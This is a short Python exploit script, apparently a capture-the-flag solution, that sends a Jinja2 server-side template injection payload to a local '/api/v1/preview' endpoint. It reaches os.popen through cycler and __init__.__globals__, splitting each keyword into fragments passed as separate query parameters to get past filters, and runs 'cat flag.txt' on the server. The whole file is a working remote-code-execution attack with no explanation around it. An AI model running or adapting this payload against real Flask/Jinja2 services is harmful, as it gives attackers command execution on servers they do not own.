#!/usr/bin/env python3
import json
import urllib.parse
import urllib.request

HOST = "http://127.0.0.1:329"

TPL = (
    "{% set g=request|attr('args')|attr('get') %}"
    "{{cycler"
    "|attr(g('a1')~g('a2')~g('a3')~g('a4')~g('a5')~g('a6'))"
    "|attr(g('b1')~g('b2')~g('b3')~g('b4')~g('b5')~g('b6'))"
    "|attr('get')(g('c1')~g('c2'))"
    "|attr(g('d1')~g('d2'))"
    "(g('e1')~g('e2')~g('e3')~g('e4')~g('e5')~g('e6')~g('e7')~g('e8')~g('e9')~g('e10')~g('e11')~g('e12'))"
    "|attr(g('f1')~g('f2'))()}}"
)

PARAMS = {
    "tpl": TPL,
    "a1": "_",
    "a2": "_",
    "a3": "in",
    "a4": "it",
    "a5": "_",
    "a6": "_",
    "b1": "_",
    "b2": "_",
    "b3": "glo",
    "b4": "bals",
    "b5": "_",
    "b6": "_",
    "c1": "o",
    "c2": "s",
    "d1": "po",
    "d2": "pen",
    "e1": "c",
    "e2": "at",
    "e3": " ",
    "e4": "f",
    "e5": "la",
    "e6": "g",
    "e7": ".",
    "e8": "tx",
    "e9": "t",
    "e10": "",
    "e11": "",
    "e12": "",
    "f1": "re",
    "f2": "ad",
}

query = urllib.parse.urlencode(PARAMS)
url = f"{HOST}/api/v1/preview?{query}"

with urllib.request.urlopen(url, timeout=10) as response:
    data = json.loads(response.read().decode())

print(f"Payload length: {len(TPL)}")
print(f"Status: {data.get('status')}")
print(f"Preview: {data.get('preview')}")
